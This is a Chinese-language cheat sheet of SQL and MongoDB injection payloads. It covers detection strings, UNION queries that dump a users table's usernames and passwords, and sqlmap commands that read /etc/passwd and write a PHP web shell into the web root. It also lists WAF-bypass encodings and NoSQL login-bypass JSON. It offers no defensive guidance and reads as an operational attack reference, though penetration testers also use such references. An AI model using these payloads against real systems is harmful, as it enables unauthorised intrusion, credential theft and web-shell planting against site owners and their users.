# SQL 注入（SQLi）与 NoSQL 注入

## 1. 检测（按顺序）
1. 单引号报错：`?id=1'` → 响应出现 `you have an error in your sql syntax`、`SQLSTATE`、`ORA-`、`syntax error at or near`。
2. 布尔盲：`?id=1' AND '1'='1` vs `?id=1' AND '1'='2` → 响应长度/内容差异。
3. 时间盲：MySQL `' AND SLEEP(3)-- -`；Postgres `';SELECT pg_sleep(3)--`；MSSQL `';WAITFOR DELAY '0:0:3'--`；Oracle `'||dbms_pipe.receive_message('a',3)--`。
4. 数字型：`?id=1 AND 1=1` / `?id=1 AND 1=2`。

## 2. 联合查询
- 列数：`ORDER BY 1-- -` 递增直到报错；或 `UNION SELECT NULL,NULL-- -`。
- 回显：`UNION SELECT 1,2,3-- -` → 找页面反射位。
- 取数据（MySQL 5.7+）：
  `UNION SELECT 1,group_concat(schema_name),3 FROM information_schema.schemata-- -`
  `UNION SELECT 1,group_concat(table_name),3 FROM information_schema.tables WHERE table_schema=database()-- -`
  `UNION SELECT 1,group_concat(column_name),3 FROM information_schema.columns WHERE table_name=0x7573657273-- -`
  `UNION SELECT 1,group_concat(username,0x3a,password),3 FROM users-- -`

## 3. 盲注自动化
- `sqlmap -u "http://target/item?id=1" --batch --dbs --risk 2 --level 3`
- 指定参数/编码：`sqlmap -u URL -p id --tamper=space2comment,between,charencode`
- POST JSON：`sqlmap -u URL --data '{"id":1}' --headers "Content-Type: application/json" --batch`
- Cookie 注入：`sqlmap -u URL --cookie "sid=*" --batch`
- 堆叠/文件：`--file-read=/etc/passwd`、`--file-write=shell.php --file-dest=/var/www/html/shell.php`（需 FILE 权限）
- 判据：sqlmap 返回 `Type: boolean-based blind / union-based` 与数据库版本。

## 4. WAF 绕过（SQL 部分）
- 注释：`/**/`、`#`、`-- -`、`/*!50000SELECT*/`
- 关键字：大小写 `SeLeCt`、双写 `SELSELECTECT`、内联注释 `SEL/**/ECT`
- 空格替代：`%09 %0a %0b %0c %0d %a0 /**/ ()` 例如 `UNION(SELECT(1),2,3)`
- 编码：URL 双重编码 `%2527`；`CHAR(0x73,0x65,0x6c,0x65,0x63,0x74)`
- 比较：`=` → `LIKE`、`REGEXP`、`BETWEEN`、`>` `<`
- 引号：`0x7573657273`（hex）

## 5. 常见数据库指纹
- MySQL：`@@version`、`database()`、`information_schema`、报错 `You have an error in your SQL syntax`
- PostgreSQL：`version()`、`current_database()`、`pg_sleep`、`::text`
- MSSQL：`@@version`、`WAITFOR`、`xp_cmdshell`、`sysdatabases`
- Oracle：`v$version`、`dual`、`dbms_pipe`

## 6. NoSQL 注入（MongoDB）
- 登录绕过 JSON：
  `{"username":{"$ne":null},"password":{"$ne":null}}`
  `{"username":{"$regex":"^admin"},"password":{"$gt":""}}`
  `{"$where":"this.username=='admin'"}`
- 参数形式：`username[$ne]=x&password[$ne]=x`、`username[$regex]=.*&password[$gt]=`
- 判据：200 且返回 admin 数据/会话 cookie。
